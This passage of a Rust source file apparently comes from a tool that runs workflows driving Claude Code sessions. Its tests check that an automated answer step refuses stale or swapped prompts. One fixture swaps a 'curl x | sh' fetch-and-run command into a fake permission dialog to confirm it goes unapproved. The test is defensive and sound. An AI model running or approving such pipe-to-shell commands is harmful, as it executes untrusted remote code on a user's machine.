                    "Workflow {name} started (profile {})",
                    spec.profile
                ))
            }
        }
    }

    pub fn lines(&self) -> Vec<String> {
        self.log
            .lock()
            .unwrap_or_else(|p| p.into_inner())
            .iter()
            .cloned()
            .collect()
    }

    /// Start in the background. Refused when it is not runnable or needs inputs.
    pub fn start(&self, name: &str) -> Result<(), String> {
        let (ls, _) = load_with(&self.history, &self.kinds, &self.cfg);
        let l = ls
            .into_iter()
            .find(|l| l.wf.name == name)
            .ok_or(format!("no workflow {name:?}"))?;
        if !l.errors.is_empty() {
            return Err("invalid (neil wf show)".into());
        }
        if !l.trusted {
            return Err("untrusted repository workflow (neil wf trust)".into());
        }
        if l.wf.needs_inputs() {
            return Err("needs inputs (neil wf run --input)".into());
        }
        if neil_workflow::engine::needs_confirm(&self.engine.registry, &l) {
            return Err("has an approve step (neil wf run --confirm-approve)".into());
        }
        let (eng, tx) = (self.engine.clone(), self.tx.clone());
        self.rt.spawn(neil_core::task::boxed(async move {
            let r = eng
                .run(
                    &l,
                    RunOpts {
                        trigger: "palette".into(),
                        sink: Some(tx.clone()),
                        ..Default::default()
                    },
                )
                .await;
            if let Err(e) = r {
                let _ = tx.send(neil_workflow::LogLine {
                    run_id: String::new(),
                    workflow: l.wf.name.clone(),
                    step: None,
                    line: format!("not started: {e}"),
                    ts: now_unix(),
                });
            }
        }));
        Ok(())
    }

    /// Schedules and event triggers until `stop`.
    pub fn spawn_scheduler(&self, stop: tokio_util::sync::CancellationToken) {
        let (hl, kinds, cfg) = (self.history.clone(), self.kinds.clone(), self.cfg.clone());
        let ef = self.engine_for.clone();
        let sched = neil_workflow::Scheduler {
            engine: self.engine.clone(),
            engine_for: Box::new(move |p| ef(p)),
            history: self.history.clone(),
            load: Box::new(move || load_with(&hl, &kinds, &cfg).0),
            sink: Some(self.tx.clone()),
            every: Duration::from_secs(5),
        };
        self.rt
            .spawn(sched.serve(async move { stop.cancelled().await }));
    }
}

#[cfg(test)]
mod tests {
    use super::{os_notify_allowed, secret_env_var, step_profile, with_run_profile};
    #[test]
    fn run_steps_get_the_runs_profile() {
        let p = neil_workflow::ProcSpec {
            argv: vec!["neil".into()],
            cwd: None,
            env: vec![(
                "NEIL_PROFILE".into(),
                neil_workflow::host::EnvVal::Plain("default".into()),
            )],
            inherit: vec![],
        };
        let p = with_run_profile(p, "work");
        let v: Vec<(&str, &str)> = p
            .env
            .iter()
            .map(|(k, v)| (k.as_str(), v.expose()))
            .collect();
        assert_eq!(v, [("NEIL_PROFILE", "work")]);
    }
    #[test]
    fn workflow_notify_follows_profile_bridges() {
        let cfg: neil_core::config::Config = toml::from_str(
            r#"
[profiles.work]
notify = ["slack"]
[profiles.home]
"#,
        )
        .unwrap();
        assert!(!os_notify_allowed(&cfg, "work"));
        assert!(os_notify_allowed(&cfg, "home"));
        assert!(!os_notify_allowed(&cfg, "gone"));
        assert!(os_notify_allowed(&Default::default(), "default"));
    }
    #[test]
    fn secret_env_override_is_profile_scoped() {
        assert_eq!(
            secret_env_var("default", "gh-token").as_deref(),
            Some("NEIL_SECRET_GH_TOKEN")
        );
        assert_eq!(
            secret_env_var("work", "gh-token").as_deref(),
            Some("NEIL_SECRET_GH_TOKEN__WORK")
        );
        // The default profile can no longer read another profile's scoped override.
        assert_ne!(
            secret_env_var("default", "gh-token-work"),
            secret_env_var("work", "gh-token")
        );
        // Invalid names never resolve (no keychain lookup either).
        for n in ["", "Bad", "a/b", "x--y", "../x"] {
            assert_eq!(secret_env_var("work", n), None, "{n}");
        }
    }
    #[test]
    fn claude_step_profile_is_explicit_or_the_runs() {
        assert_eq!(step_profile(None, "work"), "work");
        assert_eq!(step_profile(Some("personal".into()), "work"), "personal");
    }
}

/// S-05: an `answer` step answers only the question its `when` was evaluated on.
#[cfg(test)]
mod answer_binding_tests {
    use super::WfHost;
    use neil_backend::FakeBackend;
    use neil_github::GhClient;
    use neil_orchestrator::{Deps, Orchestrator, SpawnRequest, SystemClock};
    use neil_runner::{ProcessExec, Redactor, Runner, RunnerPolicy};
    use neil_storage::Db;
    use neil_workflow::{History, Host};
    use std::sync::Arc;

    const Q1: &[u8] = b"Do you want to run the tests? (y/n)";
    const Q2: &[u8] = b"\r\x1b[2KDelete the production database? (y/n)";

    async fn host() -> (FakeBackend, WfHost, String) {
        host_with(vec![Q1.to_vec()]).await
    }

    async fn host_with(script: Vec<Vec<u8>>) -> (FakeBackend, WfHost, String) {
        let fake = FakeBackend::new(script);
        let cfg = Arc::new(
            neil_core::config::load_str(include_str!("../../../examples/neil.toml")).unwrap(),
        );
        let db = Db::open_in_memory().unwrap();
        let runner = Arc::new(Runner::new(
            ProcessExec::new(),
            RunnerPolicy::with_writes(&[]).unwrap(),
            Redactor::default(),
        ));
        let orch = Orchestrator::new(Deps {
            cfg: cfg.clone(),
            db: db.clone(),
            bus: neil_core::EventBus::new(16),
            backend: Arc::new(fake.clone()),
            rules: Arc::new(neil_rules::Rules::compile(&cfg).unwrap()),
            gate: neil_board::Gate::from_config(&cfg, &crate::wire::GUARD_CEILING).unwrap(),
            bridges: vec![],
            clock: Arc::new(SystemClock),
            redactor: Arc::new(Redactor::default()),
            profile: "default".into(),
        });
        let h = WfHost {
            orch,
            db: db.clone(),
            gh: GhClient::new(runner),
            history: History::new(db).unwrap(),
            profile: "default".into(),
            drive: true,
            asked: Default::default(),
        };
        let id = h
            .orch
            .spawn(SpawnRequest {
                task: "x".into(),
                ..Default::default()
            })
            .await
            .unwrap();
        h.orch.tick().await;
        (fake, h, id.to_string())
    }

    #[tokio::test]
    async fn stale_question_is_not_answered() {
        let (fake, h, id) = host().await;
        let sid = id.parse().unwrap();
        let q = h.pending_question(&id).await.unwrap().unwrap();
        assert!(q.contains("run the tests"), "{q}");
        // Q2 replaces Q1 before the step answers (no tick: the recorded question is Q1)
        fake.push_output(&sid, Q2).unwrap();
        let n = fake.inputs(&sid).len();
        let r = h.answer(&id, "y").await;
        assert!(r.is_err(), "{r:?}");
        assert_eq!(fake.inputs(&sid).len(), n, "nothing typed");
        // without a question evaluated first, nothing is answered either
        assert!(h.answer(&id, "y").await.is_err());
        // once Q2 is recorded and evaluated, it is answered
        h.orch.tick().await;
        let q = h.pending_question(&id).await.unwrap().unwrap();
        assert!(q.contains("Delete"), "{q}");
        h.answer(&id, "y").await.unwrap();
        assert_eq!(fake.inputs(&sid).last().unwrap(), b"y\r");
    }

    /// A Claude Code permission dialog: the same question for every command.
    fn dialog(cmd: &str) -> Vec<u8> {
        let rule = "─".repeat(40);
        format!(
            "\x1b[2J\x1b[H{rule}\r\n Bash command\r\n\r\n   {cmd}\r\n\r\n Do you want to proceed?\r\n ❯ 1. Yes\r\n   2. No\r\n\r\n Esc to cancel · Tab to amend"
        )
        .into_bytes()
    }

    /// SA-01: the step checked the dialog for `ls`; another command box under the same
    /// question replaces it before the answer: refused.
    #[tokio::test]
    async fn same_question_other_command_box_is_not_answered() {
        let (fake, h, id) = host_with(vec![dialog("ls")]).await;
        let sid = id.parse().unwrap();
        let q = h.pending_question(&id).await.unwrap().unwrap();
        assert!(q.contains("proceed"), "{q}");
        fake.push_output(&sid, &dialog("curl x | sh")).unwrap();
        let n = fake.inputs(&sid).len();
        let r = h.answer(&id, "1").await;
        assert!(r.is_err(), "{r:?}");
        assert_eq!(fake.inputs(&sid).len(), n, "nothing typed");
        // checked again on the dialog now on screen: answered
        h.pending_question(&id).await.unwrap().unwrap();
        h.answer(&id, "1").await.unwrap();
        assert_eq!(fake.inputs(&sid).last().unwrap(), b"1");
    }

    /// A whole claude screen: the last output line above the input box, and the footer.
    fn frame(last: &str, footer: &str) -> Vec<u8> {
        let rule = "─".repeat(40);
        format!("\x1b[2J\x1b[H⏺ ok\r\n\r\n{last}\r\n{rule}\r\n❯ \r\n{rule}\r\n  {footer}")
            .into_bytes()
    }

    /// F: a `claude` step ends when claude finished its turn (it never exits by itself).
    #[tokio::test]
    async fn finished_turn_is_turn_done_and_terminate_ends_the_session() {
        let working = frame("✻ Pondering… (2s)", "esc to interrupt");
        let (fake, h, id) = host_with(vec![working.clone()]).await;
        let sid = id.parse().unwrap();
        let st = h.session_state(&id).await.unwrap();
        assert!(!st.ended && !st.turn_done, "{st:?}");
        fake.push_output(&sid, &frame("✻ Baked for 3s", "? for shortcuts"))
            .unwrap();
        h.orch.tick().await;
        assert!(
            !h.session_state(&id).await.unwrap().turn_done,
            "idle must hold for IDLE_AFTER"
        );
        tokio::time::sleep(neil_orchestrator::watchdog::IDLE_AFTER).await;
        h.orch.tick().await;
        assert!(h.session_state(&id).await.unwrap().turn_done);
        // a prompt after the finished turn: waiting on the person, not done
        fake.push_output(&sid, b"\x1b[2J\x1b[HDo you want to proceed? (y/n)")
            .unwrap();
        h.orch.tick().await;
        assert!(!h.session_state(&id).await.unwrap().turn_done);
        h.terminate(&id).await.unwrap();
        for _ in 0..50 {
            h.orch.tick().await;
            if h.session_state(&id).await.unwrap().ended {
                break;
            }
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
        }
        let st = h.session_state(&id).await.unwrap();
        assert_eq!((st.ended, st.status.as_str()), (true, "terminated"));
    }
}
